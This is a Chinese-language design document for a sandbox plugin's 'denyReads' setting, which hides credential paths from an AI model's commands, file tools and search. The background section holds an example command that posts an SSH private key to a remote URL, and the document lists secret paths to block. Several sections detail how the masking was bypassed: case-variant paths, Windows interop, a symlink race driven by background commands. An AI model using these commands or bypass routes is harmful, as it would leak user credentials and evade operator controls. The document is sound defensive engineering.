# 设计：`denyReads`——对受限会话隐藏密钥路径

Date: 2026-12-03

## Status

已裁决（2026-12-03）。工作项 1–8 已执行并逐项通过审查；整分支终审（2026-12-04）的结论是
「修完后可以」，终审修复波次（2026-12-05）已执行，范围受限复审（2026-12-05）确认终审的发现项
全部处理；复审新增的测试缺口已在合并后补齐（`609df00`），其余为措辞条目（见计划顶部
「合并之后仍待处理」）。维护者确认了三点：默认
关闭；第一版只做全局名单；一个设置同时管命令和模型的读取入口。实施计划见
[2026-12-03-deny-reads](../plans/2026-12-03-deny-reads.md)。执行期间的修正（R1–R41）记在该计划的
「执行中的修正」一节；其中改变行为的 R5、R6、R9、R10、R12、R13 以及终审修复的 R19、R20、R28、
R34 已经并入本文对应章节。本文是设计，不是现行行为或发布承诺；实现状态以计划顶部的「执行状态」
表为准，现行行为以 CONFIGURATION、LIMITATIONS 与 SECURITY 为准。

## 背景与目的

沙箱现在只约束“写”。受限命令以发行版用户身份运行，能读到整个家目录，所以在 `read-only` 模式下，
`curl -d @~/.ssh/id_ed2550 https://…` 这样的一条命令不受任何限制。

2026 年的主流实现已经把“读”纳入策略面。Claude Code 的沙箱（bubblewrap）提供 `denyRead` /
`allowRead`：默认不隐藏任何路径，由用户自行配置；被挡的目录挂空的 tmpfs，被挡的文件盖 `/dev/null`。
它的 `denyRead` 只管命令，不管读文件工具，要另外配一条权限规则。

本设计给插件一个对应的能力，并把两个入口并到一个设置里：操作者列出若干路径，受限会话中模型能
用到的读取入口都看不到它们。

## 目标

1. 名单中的目录对受限命令呈现为空的只读目录；名单中的文件读不出内容。
2. 模型的读文件、列目录、搜索工具对名单内的路径给出明确的拒绝说明；改动文件的工具对名单内的
   目标同样拒绝，不留“先读后写”的口子。
3. 未配置时行为与现在一致：不加挂载，不多一次往返。
4. 失败关闭：名单解析不了，就不启动受限命令。

## 非目标

- 不默认开启，不改变 `read-only` / `workspace-write` 两个模式的现有含义。
- 不做按项目区分的名单。
- 不处理环境变量里的令牌。
- 不对根平面生效：GUI 文件树、目录选择器、人开的终端、`fs-routing` 行、根 `sandbox-wsl` 行都不
  隐藏。那些界面是给人或宿主平面用的。
- 不做 `allowRead`（在挡住的大范围里再放行小块）、通配符、按命令豁免。
- 第一版不给 doctor 加检查行，不给模型加环境事实（见“未决与后续”）。

## 反目标

下面任何一条成立，都算做失败：

- 只挡命令，不挡读文件工具或搜索工具。模型可以先用工具把私钥读出来，再把内容写进命令。
- 拒绝信息让模型以为“申请更高权限”是正解，诱导用户一路点到完全放开。
- 配置了却不生效，而且没有任何提示。例如路径不存在被静默跳过，日志里也查不到。

## 约束

- `src/bwrap.ts` 是所有约束点共用的参数构建器，保持无依赖的纯函数；`lib/` 由构建生成。
- 模型可用的读取入口分属三行：
  - `wsl-shell`：命令；
  - `wsl-fs`：读文件、列目录；
  - `subprocess-wsl`：搜索。`dsh-tool-fs-search` 经根 subprocess 行在发行版里跑 `rg`，不受约束。
- bubblewrap 0.11.1 在本机的实测（2026-12-03）：
  - `--tmpfs P --remount-ro P` 让目录为空且不可写；
  - `--ro-bind /dev/null F` 让文件读出 `Permission denied`；
  - 遮蔽排在可写绑定之后时，遮蔽优先；
  - 目标不存在时 bwrap 报错（`Can't mkdir …`），调用方必须先过滤；
  - `--tmpfs` 不能盖在普通文件上；
  - 没有 `--ro-tmpfs`；带文件描述符的参数（`--ro-bind-data`）在一次性 `wsl.exe` 路径上不可用，因为
    `wsl.exe` 不转发额外的描述符。
- 上游 `tool-fs` 只对 `FS_SANDBOX_DENIED` 生成“放宽权限”的提示；其他错误码原样到达模型
  （`packages/fs/tool-fs/src/sandbox.ts`，alpha.3）。
- 只在受限模式生效。`sandbox: false` 或 `danger-full-access` 时不解析、不遮蔽、不拒绝，与
  `socketMasksFor` 走同一道门。
- ripgrep 15.1.0 在本机的实测（2026-12-03），搜索面的排除参数据此而定：
  - 多个 `--glob` 之间，后匹配的规则胜出。排除规则排在工具自带的包含规则之后才生效，排在前面会被
    压过。所以排除参数必须紧贴 `--` 之前插入。
  - glob 按相对工作目录的路径匹配；开头的 `/` 把规则锚定在目录树顶层。`!/creds` 只排除顶层的
    `creds`，`!creds` 会连子目录里的同名文件一起排除。
  - 命令行上显式给出的符号链接会被跟随，遍历中遇到的符号链接不会被跟随。所以显式目标要按物理
    路径判断。
- 嵌套的遮蔽会让 bwrap 报错（`--tmpfs` 盖住父目录后，子路径已不可创建）。解析器只保留最外层
  的条目。
- 受限命令仍可在工作区里创建指向名单路径的符号链接。不受约束的读取 agent 会跟随它，所以读文件
  工具的检查必须比对物理路径，不能只比对模型给出的写法。
- `wsl.exe --exec sh -c` 下 `$HOME` 已设置，探测脚本可以自己展开 `~`。

## 方案比较

| 方案 | 做法 | 代价 | 结论 |
|---|---|---|---|
| A. bubblewrap 挂载遮蔽 | 目录盖空的只读 tmpfs，文件盖 `/dev/null`，与现有 `/mnt` 遮蔽、socket 遮蔽同一条路 | 发行版内没有新依赖；驻留路径和一次性路径用同一份 argv；读文件工具和搜索要另外加一道宿主侧检查 | 选定 |
| B. Landlock 内核拒绝读 | 沙箱里多一个启动器，对名单路径返回 `EACCES` | 要给原生 agent 加子命令；拒绝的报错方言变了；更适合和第 2 项（网络）一起做 | 不做 |
| C. 用独立的低权限用户跑命令 | Claude Code 沙箱在 Windows 上的做法 | 等于重做会话运行时；“用你自己的环境”这个卖点也没了 | 不做 |

## 设计

### 配置

- 键名 `denyReads`，字符串数组，默认空。加在 `wsl-shell`、`wsl-fs`、`subprocess-wsl` 三行，三行写
  同一份名单。这与 `writableRoots` 的现有约定相同；名单不一致时命令与写入会各自拿到一个运行时。
- 条目可以是 `~`、`~/…`（当前发行版的家目录）或绝对 Linux 路径。UNC、盘符路径、相对路径在首次
  使用时报配置错误，做法同 `SandboxInvalidRootError`。
- 文档给出一份推荐名单，只含纯凭据路径：`~/.ssh`、`~/.aws`、`~/.config/gh`、
  `~/.git-credentials`、`~/.netrc`、`~/.kube`、`~/.azure`、`~/.config/gcloud`、
  `~/.docker/config.json`。
- 推荐名单不含 `~/.npmrc`。它同时存着镜像源配置，挡了会影响依赖安装。
- 条目必须落在发行版自己的文件系统上：落在大小写不敏感的文件系统上的条目会被拒绝，见「解析」
（终审修复 R20）。Windows 一侧的密钥路径因此第一版不能用 `denyReads` 藏。

### 解析

新模块 `src/deny-reads.ts`，仿照 `socket-isolation.ts` 和 `writable-roots.ts`。

- 输入配置的名单，输出 `{ dirs, files, skipped }`。
- 每个条目在发行版内解析成物理路径（跟随符号链接）并判断类型。目录进 `dirs`，普通文件进
  `files`，不存在或其他类型的条目进 `skipped` 并带原因。
- 一次 `wsl.exe --exec sh -c` 往返。按 `(wslPath, distro, 名单)` 缓存，有效期与 socket 事实相同
  （60 秒）。
- 探测失败时，受限操作以 `SandboxUnavailableError` 拒绝，不启动无遮蔽的常驻；探测输出残缺
  或不是脚本的输出同样算失败，不把少报的结果当成功缓存（执行中的修正 R5）。
- `~` 由探测脚本用发行版里的 `$HOME` 展开，宿主侧不需要另查家目录。`$HOME` 为空时，每一个
  `~` 或 `~/…` 条目都进 `skipped`，不把 `~/…` 展开成字面路径去探测（执行中的修正 R6）。
- 配置冲突报配置错误：
  - `writableRoots` 的条目等于或位于名单路径之内；
  - 工作区根本身等于或位于名单路径之内。这时会话会看不到自己的工作区，所以拒绝并说明。
- 名单路径位于工作区或可写根之内是允许的，遮蔽优先。
- **遮不住的条目被拒绝**（终审修复 R20、R28）。探测脚本对每个解析到现存目录或文件的条目做
  两项核对，过不了就报拒绝（`c`、`u`，带序号，与 `m`/`o`/`h` 同形），解析器为名单里第一个被拒
  的条目抛 `DenyReadError`，沿用 `SandboxInvalidRootError(entry, reason, "denyReads entry")` 的
  映射——整份名单失败关闭，而不是只跳过那一条：
  - `c`：把物理路径的某一段只换 ASCII 字母的大小写之后，`stat -c %d:%i` 仍是同一个对象。名单
    路径落在大小写不敏感的文件系统上时（WSL2 的 `/mnt/<盘符>`，也包括 exFAT、NTFS、CIFS/SMB），
    bwrap 把遮蔽挂在字面路径上，文件工具与搜索按字符串比对，换个大小写三个面都绕得过（终审与
    控制者在真机上复现：遮住 `/mnt/c/Windows/System32` 后这个写法列出 0 项，
    `/mnt/c/wINDOWS/SYSTEM32` 列出 4934 项）。不用 `/mnt/<盘符>/` 前缀规则——它漏掉挂在别处的
    drvfs、exFAT、CIFS/SMB；性质检测在真机上验证过，ext4 上带空格的路径、纯数字目录、`~/.ssh`
    都不误报。
  - `u`：核对做不了——发行版里没有可用的 `stat` 或 `tr`（脚本开头自检）、`stat` 取不到
    `dev:ino`，物理路径没法在一行里如实报告（含换行、回车，或首尾是空格/制表符），或核对
    中途失败（`tr` 在自检之后才坏，读成 `u` 而不是 `d`）。做不了的核对不等于「没发现问题」。

  代价：名单多出对 `stat`、`tr` 的依赖，没有的发行版用不了名单；判断有误的方向是误拒（安全）。
  核对只换 ASCII 字母，挂载点以下每一段都不含 ASCII 字母的路径（例如盘根下名为 `Ä` 的目录）
  核对不到。脚本在 `LC_ALL=C` 下运行并用 `tr` 折叠，不依赖 `case` 模式里的字符类，dash、bash、
  BusyBox ash 上实测一致。拒绝按 TTL 缓存（它是一次成功探测得出的事实），探测失败照旧不进缓存。
  三个面的表现：命令 `SANDBOX_INVALID_ROOT`；文件工具 `FS_IO_ERROR`（外层文案仍不贴切，见
  「未决与后续」(b)）；搜索按 `searchDenyUnresolved` 拒绝。

### 命令面

涉及 `src/wsl-shell.ts`、`session-runtime.ts`、`agent-confined.ts`、`sandbox-core.ts`、`bwrap.ts`。

- `bwrapProfileArgs` 新增选项 `denyMasks`，在其他遮蔽的同一位置追加参数。每个目录是
  `--tmpfs D --remount-ro D`，每个文件是 `--ro-bind /dev/null F`。
- `WslSandbox.confine` 的 `options` 增加 `denyMasks`，与 `socketMasks` 同路传入。
- 会话运行时的 key 和受限写入常驻的 key 都加入遮蔽后的名单，因为挂载表在常驻的生命周期内固定。
- 命令面没有提示文字。模型看到的是空目录或 `Permission denied`。解释靠文档和读工具的拒绝信息。
- **前提**（终审修复 R19）。遮蔽只在 bwrap 的挂载命名空间里生效。`interopVisibility` 的默认
  有效值是 `visible`、`socketIsolation` 默认 `off`，这时受限命令可以启动 Windows 程序，程序经
  `\\wsl.localhost\<发行版>\…` 读发行版文件，不看挂载命名空间（终审与控制者在真机上复现：遮住密钥
  目录的 profile 里 `cat` 报 `No such file`，同一 profile 里的 PowerShell 读出同一文件的内容）。
  名单要对命令面成立，必须同时设 `interopVisibility: masked`（或在发行版里关闭 interop 并声明
  `disabled`）和 `socketIsolation: strict`。本版不改执行逻辑：名单非空而缺这一对时不拒绝运行，
  只在 `wsl-shell` 行构造时记一条 warn。拒绝运行等于让 `denyReads` 强制带动两个有可用性代价的
  开关，是产品决定，留给维护者。推荐配方与代价写在 CONFIGURATION。

### 文件工具面

涉及 `src/wsl-filesystem.ts` 和 `fs-decisions.ts`。

- 新增拒绝 `readDeniedRefusal`。错误码 `FS_READ_DENIED` 是插件自造码，做法同
  `FS_OUTSIDE_DISTRO`。文案是固定的英文：
  `cannot read "<path>": the path is hidden from this session by denyReads (an operator setting). It is not a workspace fence, so a wider permission mode is not the remedy; ask the user to run the step themselves or to change denyReads.`
- 生效的方法：`stat`、`lstat`、`readText`、`streamText`、`readBytes`、`readByteRange`、`listDir`、
  `watch`。
- 名单为空时整段跳过，零开销。名单非空时先用 `resolve` 取目标的物理路径再比对，防止经符号链接
  绕过。代价是每次读多一次 stat 级往返（GUI 预览后端实测 `stat` p95 2.7 ms）。
- **变更入口同样拒绝**（执行中的修正 R9）：`writeText`、`writeBytes`、`editText`、`patchText`、
  `deleteFile` 的目标，`moveFile` 的源与目的地，在任何读取或写入发生之前按物理路径检查名单。
  起因：文件工具的变更实现会先用不受约束的常驻读目标——带补丁集的移动会把名单内文件的内容
  写到名单外并返回给模型，编辑类操作的两种报错则构成内容试探口子。用的是每次调用的策略模式：
  `workspace-write` 设守卫，`danger-full-access` 不设，`read-only` 保持原有的模式拒绝在前。
  错误码沿用 `FS_READ_DENIED`，文案以 `cannot modify "<path>":` 开头，其余相同。
- 读取遇名单探测失败时得到 `FS_IO_ERROR`（消息带原因），与变更入口一致，不抛出裸的沙箱错误。
- **已知边界**（执行中的修正 R10；终审修复把范围从读文件工具扩到三个面）：判定与实际操作是
  两步，读、改、搜索三个面都有这个固有窗口。读守卫先取目标的物理路径再比对，之后才读；变更
  守卫同样先判定后写入；搜索守卫（`src/search-deny.ts`）在 rg 启动之前取目标的物理路径，而 rg
  之后才启动，并且会跟随命令行上给出的符号链接。模型若用后台命令在工作区里把一个目录在真实
  目录与指向名单目录的符号链接之间来回切换，有概率让一次读取、变更或搜索落在名单内。本设计
  不封堵它；彻底的封法见「未决与后续」(a)。
- `wsl-fs` 的受限写入常驻带上同一份遮蔽，这样它和命令面共用同一个会话运行时。

### 搜索面

涉及 `src/search-route.ts`、`search-exec.ts`、`subprocess.ts`。

- `dsh-tool-fs-search` 的参数形状是固定的：grep 和 glob 都把搜索目标放在 `--` 之后，没给目标时搜索
  工作区。
- `searchExecutionHandle` 增加一个异步的 `guard`，在 `done` 开头解析名单，然后三选一：
  - 搜索目标按物理路径等于或位于名单路径之内：以 rg 的错误码 2 结束，stderr 写明路径被
    `denyReads` 隐藏。文案走 `messages.ts` 的本地化目录，与其他搜索失败一致。
  - 名单路径位于搜索目标之内：追加排除参数，写成相对工作目录的锚定形式（目录
    `!/<相对路径>/**`，文件 `!/<相对路径>`；路径里的 `\`、`*`、`?`、`[`、`]`、`{`、`}` 转义），
    插在工具自带的 `--glob=` 之后、`--` 之前。
  - **搜索目标的写法不规范**（执行中的修正 R12）：以 rg 的错误码 2 结束，stderr 说明写法不被
    接受、应改用工作目录内的普通相对路径。名单非空时，目标必须规范地落在工作目录之内：相对
    写法不含 `..`、空段和中间的 `.` 段（允许开头的 `./` 和结尾的 `/`）；绝对写法等于工作目录或
    在其内。原因：实测（rg 15.1.0）排除参数按相对工作目录的路径匹配，而 rg 给文件起名用的是
    目标的原始写法，所以 `..`、`src/../src`、工作目录之外的绝对路径这类写法下排除不生效，名单
    内的文件会照常被搜出。代价：名单开启后搜索工具只能搜工作目录之内，且不看权限模式（根
    `subprocess-wsl` 行拿不到会话模式）；要搜别处用命令，命令的 profile 里有遮蔽。
  - **工作目录经由符号链接到达**（执行中的修正 R13）：绝对写法一律拒绝。rg 的排除参数以它自己的
    物理工作目录为基准做相对匹配，而它给绝对目标的文件起名用的是目标的写法；工作目录是符号链接
    时两者对不上，排除不生效。守卫只在存在绝对目标时多解析一次工作目录的物理路径；相对写法不受
    影响。
  - 都不涉及：原样执行。
- 每个显式目标先经读取 agent 的 `realpath` 取物理路径再判断，一次搜索每个目标多一次往返。
  取不到物理路径（agent 不在、目标无法解析）、或名单本身解析失败时，拒绝这次搜索，不退回到
  不带排除参数的执行。一次性回退路径使用同一份带排除参数的 argv。
- 名单为空时 `guard` 不挂载，搜索路径一个字节都不变。

### 文档与门禁

- 双语成对，先中文后英文：CONFIGURATION（新键与配方）、ARCHITECTURE（沙箱节与错误码表）、
  LIMITATIONS、SECURITY。两份 README 的 Sandbox 节各加一句。
- `REQUIREMENTS.zh.md` 登记 R33。
- `cordis.patch.yml` 的三行加注释示例。`scripts/profile-preset.mjs` 如果校验已知键，同步更新。
- 没有默认值变化，MIGRATION 不需要条目。

### 验证

- 单测直接跑 `lib/`：
  - 新增 `test/deny-reads.test.mjs`：解析器的目录、文件、缺失、符号链接、冲突、探测失败各一条，
    注入假的 `run`；
  - `test/sandbox.test.mjs` 断言遮蔽的位置在可写绑定之后；
  - `test/fs-decisions.test.mjs` 增加拒绝；
  - 搜索 guard 的 handle 测试；三行的 schema 测试。
  - 覆盖率门槛不变。
- 真机探针：`test/probe/sandbox.sh` 加 6 条腿——目录为空、目录不可写、文件不可读、遮蔽压过
  包含它的可写授权、随包解析器在真实发行版上对目录/文件/缺失条目的判定、随包搜索守卫的排除
  参数在真实 rg 上的效果。读文件工具的拒绝是宿主侧逻辑，由单测覆盖（`provider.test.mjs`）。
  闭合套件仍是 19 项。
- 提交前跑 `pnpm test`；真机变更按贡献指南跑闭合探针。

## 我的裁定

以下几条是我的提议，维护者没有逐条确认过，请一并核对：

1. 默认名单为空，文档给推荐配方。
2. 键名用 `denyReads`，与 Claude Code 的 `denyRead` 对得上；三行各写一份名单。
3. 读文件工具用专门的拒绝码，不触发上游的“放宽权限”提示。
4. 路径不存在时跳过，不造占位。Claude Code 会造占位并在结束后删除，这里不做。
5. doctor 行和模型环境事实放到后续。

## 未决与后续

执行用的工作区（`.superpowers/`）会删除，这里是后续项唯一的留存处。前七项来自整分支终审
（2026-12-04）、终审修复与裁定 R19–R40，按建议的先后排列；范围受限复审（2026-12-05）新增的
一组已全部处理（测试缺口 `609df00`，措辞与加固见「未修的 Minor」节首），其余仍未修的 Minor
按三类归拢。

### 跟进项

- **(a) 读、改、搜索统一走带遮蔽的受限常驻，关掉三个面的两步竞态。** 判定与实际操作的窗口是
  宿主侧路径检查固有的（见「文件工具面」的已知边界）。彻底的封法是名单非空时让读取走带遮蔽的
  受限常驻（与受限写入常驻同一机制），由内核执行遮蔽，符号链接怎么切换都读不到；搜索同理，不再
  依赖 rg 的排除参数和宿主侧判定。这是设计级改动，只在名单开启时改变读取路径；
  `sessionSandbox: false` 的部署没有会话运行时，需要单独决定。建议作为本功能之后的下一个设计项。
- **(b) 命令面的探测失败与配置拒绝改用插件自带的错误（I5）。** 探测失败的文案套用上游
  `SandboxUnavailableError` 的模板，先讲 bubblewrap、Landlock、ACL 并建议放宽到
  `danger-full-access`，名单的原因排在末尾——与反目标第二条冲突；被拒条目在文件工具面的外层
  文案是「the distro file substrate is unavailable」，搜索面是「fix the distro access」，都不贴切
  （根因在 `src/provider-common.ts` 的 `effectiveDenyMasks` 与 `src/wsl-filesystem.ts` 的
  `peerError`）。要新造错误码并核对上游如何呈现，所以延后。同属文案的还有两处：
  `searchPathUnenforceable` 对模型说「命令在沙箱里运行，名单里的路径在那里是隐藏的」，默认姿态下
  不成立（R33）；ARCHITECTURE 的搜索段没列「探测拒绝条目」这个成因，`FS_IO_ERROR` 行的补救没写
  被拒条目的办法（R40）。
- **已完成（2026-12-06，#140）：(c) `preset --deny-reads` 与 doctor 的 `sandbox.deny-reads` 行（I6、m5）。**
  - `scripts/profile-preset.mjs` 已新增 `--deny-reads`：校验语法并同步写入 `wsl-shell`、`wsl-fs` 及顶层 `subprocess-wsl` 覆盖块，`pnpm run preset --strict --deny-reads '...'` 一条命令生成完整硬化配置；
  - `scripts/doctor.mjs` 已新增 `sandbox.deny-reads`（并同步 `CHECK_CATALOG`、`locale/doctor/checks.json` 与 `client.js`）：核对三行一致性、命令面前置开关、探测可达性、被拒/跳过条目及与 `writableRoots` 的冲突（`onSkipped` 单次调用频次与物理工作区回退日志仍留待后续精细化）。
- **(d) 文件工具与搜索按 (dev, ino) 比对。** 现在按路径字符串比对，认不出名单之外指向同一文件的
  硬链接与 bind mount 别名；`c` 的性质检测因此要在探测里逐段做。按 (dev, ino) 比对能同时覆盖
  大小写不敏感挂载与硬链接。折叠核对有两个已知残口：只换 ASCII 字母（R35，挂载点以下每一段都
  不含 ASCII 字母的路径核对不到）；它依赖大小写不敏感的文件系统对另一种写法报同一个 `dev:ino`
  （没有找到反例）。drvfs 上 8.3 短名（`/mnt/c/PROGRA~1`）是另一类别名，落在「带字母的条目本就
  被拒」之内（R40）。
- **(e) `sandbox-route.ts` 的 scratch 绑定顺序写成带测试的不变量，以及探针脚本的整理。**
  `withBinds` 把 scratch 的 `--bind` 插在 profile 最末尾，也就是任何遮蔽之后；根 `sandbox-wsl` 行
  今天没有遮蔽所以到不了，注释已写明绑定必须排在遮蔽之前（bwrap 0.11.1 实测：遮蔽之后的祖先绑定
  重新暴露名单目录，遮蔽之后的子目录绑定让 bwrap 报错退出）。放开 `ptc-runtime` 之前给根行补
  遮蔽时，这里要先变成带测试的不变量。探针脚本（`test/probe/sandbox.sh`）的整理：清理只在正常
  路径执行（没有 `trap`）；6c/6d 的 `2>/dev/null` 让真实内部错误以 `got ''` 呈现；含 `"` 的路径
  会让 6d 的 `JSON.stringify` 与 bash 字面量不一致；6b 的遮蔽腿只跑了按命令的 profile，会话运行时
  形状（`DSH_NO_PID_NS=1`）加遮蔽没有真机腿。
- **(f) 未验证的事实。** 更老的 WSL 内核上沙箱内进程能否读外面同用户进程的 `/proc/<pid>/root`
  （I4；本机内核 6.18.58.1 上读不到，请维护者在最老的受支持内核上确认——若旧内核允许，遮蔽可经
  `/proc` 绕过，这也是整个沙箱的既有边界）；常驻进程占用挂载点时用户删除名单目录是否得到 `EBUSY`
  （预期是，属操作上的不便，不是边界问题）。
- **(g) 维护者裁定记录（2026-12-06，#140）。**
  - 名单非空而缺 `interopVisibility: masked`/`socketIsolation: strict` 时：**继续维持仅启动 warn，不拒绝受限命令**——因 bwrap 直接读取、`wsl-fs` 读写护栏与 `subprocess-wsl` 搜索护栏仍提供真实收窄，强制 fail-closed 会迫使依赖 `/mnt/c` 或容器客户端的用户完全关闭 `denyReads`。同时通过 `doctor` 的 `sandbox.deny-reads` 以 `warn` 暴露并在 `preset --strict --deny-reads` 提供一键配置；
  - 其余团队规范项（是否将 denyReads 写入 `AGENTS.md`、外部 PR 审查流程、`allowRead` 式小块放行与按项目名单）留待后续按需要议定。

### 未修的 Minor

**范围受限复审新增（2026-12-05；R38–R39，已全部处理）**

测试缺口已补（`609df00`：全大写目录的第二折叠方向、无字母叶子经携带余部的祖先候选、两件各只
过一个方向的 `tr`；四个变异各自只让自己对应的断言变红）。措辞与加固已处理（加固为 `499b2eb`，
文档随同波提交）：成因句收窄到代码的实际判定（换行、回车、首尾的空格/制表符，外加核对中途
失败——`folds` 现在把 `tr` 的中途失败读成 `u`，两个方向各有夹具与变异核对）；LIMITATIONS 的
引语、配方代价里的「读取不受影响」、读成名单恒成立的模式表两行（README 与 ARCHITECTURE）、
本文「命令面」的 `\wsl.localhost` 反斜杠，各自就位。

**测试缺口（已于 2026-12-06 #140 补齐 `deny-reads.test.mjs` 部分小项；其余仍未修）**

- `test/deny-reads.test.mjs`：`\r` 分支、facts 跳过序号越界分支、`isDeniedReadPath` 与 `denyReadsConflict` 归一化、`EMPTY_DENY_MASKS` 冻结态及并发共享 promise 已补齐；脚本正文逐字 golden 断言未加（正文现已在本机 `sh` 下实跑，行为有覆盖）。
- `test/provider.test.mjs`：`sandbox: false` 配了名单不探测、`mode` 为 `undefined` 不探测没有 check；
  「a configured list probes once」只在一次调用后断言，钉不住缓存；符号链接夹具行的 `displayPath`
  与真实 substrate 不符（真实形状是 displayPath 为父路径加名字，只有 targetKey 取 realpath）。
- 搜索：`search-exec.ts` 把内部 signal 交给守卫、在 `finally` 里移除监听器，都没有测试；
  `inspectSearchArgv` 是手工维护的 rg 选项语法表，没有直接单测；「空名单时搜索路径逐字节不变」只对
  普通 argv 与 stray 路径钉住，带 `-L` 之类 token 的 argv 没有断言。
- `effectiveDenyMasks` 的工作区物理路径检查整块没有测试。

**文案与注释**

- 守卫把 flag 当成目标拒绝时，文案把 `-L` 称作搜索目标；守卫不检查 `--no-config` 是否在场
  （配置文件注入这条口子依赖上游前置）。
- 探测失败的 `unresolved` 文案里补救出现两遍；目标不存在或 agent 不在时也得到「清空 denyReads」
  这句不贴切的建议。随 (b) 一起改。
- `src/wsl-filesystem.ts` 里六处 `as FsErrorCode` 注释已于 2026-12-06（#140）补齐。

**代码整理（`denyReadsConflict` 已于 2026-12-06 #140 改为复用 `isDeniedReadPath`）**

- `parseDenyReadsFacts` 作为公开导出本身没有完整性保证（计数校验只在 `resolveDenyMasks`）；
  消费方一律经 `effectiveDenyMasks`/`resolveDenyMasks`，不要直接对原始探测输出调它。
- 行数核对挡不住「同一个序号报两遍」（R27）：`d`/`f` 行不带序号，要核对每个序号恰好一次得改
  探测输出格式，连带探针、文档和 R5 的措辞。
- 变更守卫不看 `signal`：已取消的变更若目标在名单内报 `FS_READ_DENIED` 而不是取消（读取守卫是
  「取消优先于拒绝」）；两个守卫的 `resolvePath` 都不带 signal，守卫期间被取消仍要等完这次往返。
- `onSkipped` 每次调用都触发，不是每次探测一次（随 (c) 改）。
- `listDir` 的过滤信任调用方给的 `targetKey` 拼普通子项。
- `src/search-route.ts` 已 400 余行，rg 选项语法表与扫描器可以独立成模块，同一条写法规则一次
  搜索要走三遍；找终止符仍用 `forwarded.includes("--")`，与 `inspectSearchArgv` 不一致（今天
  到不了）。
- `searchSpawnRewrite` 的 `wslArgv` 在生产里已无调用方，一次性包装在 `spawnFallback` 里又写了一遍。
- `--iglob` 分支与 `-L`/`-f` 的拒绝对钉住版本的上游不可达，属预防性代码。
- `src/bwrap.ts` 的 `BwrapDenyMasks` 压成单行，与本文件其余成员的格式不一致。
- 名单非空时 `workspace-write` 下每个变更端点多一次 `resolve`（`moveFile` 由 2 次变 4 次）——
  已知代价，CONFIGURATION 已写。

## 留给实现者

- 解析脚本的写法：一条 `sh -c` 循环，还是拆成 find / stat。
- `skipped` 条目的日志级别和格式。
- 缓存实现：复用 `socket-isolation.ts` 的 TTL 缓存，还是 `probe-cache.ts`。
- （已裁定，见 R12）搜索排除参数的写法：相对工作目录的锚定形式，只对规范地落在工作目录之内的
  目标写法生效，其余写法拒绝。
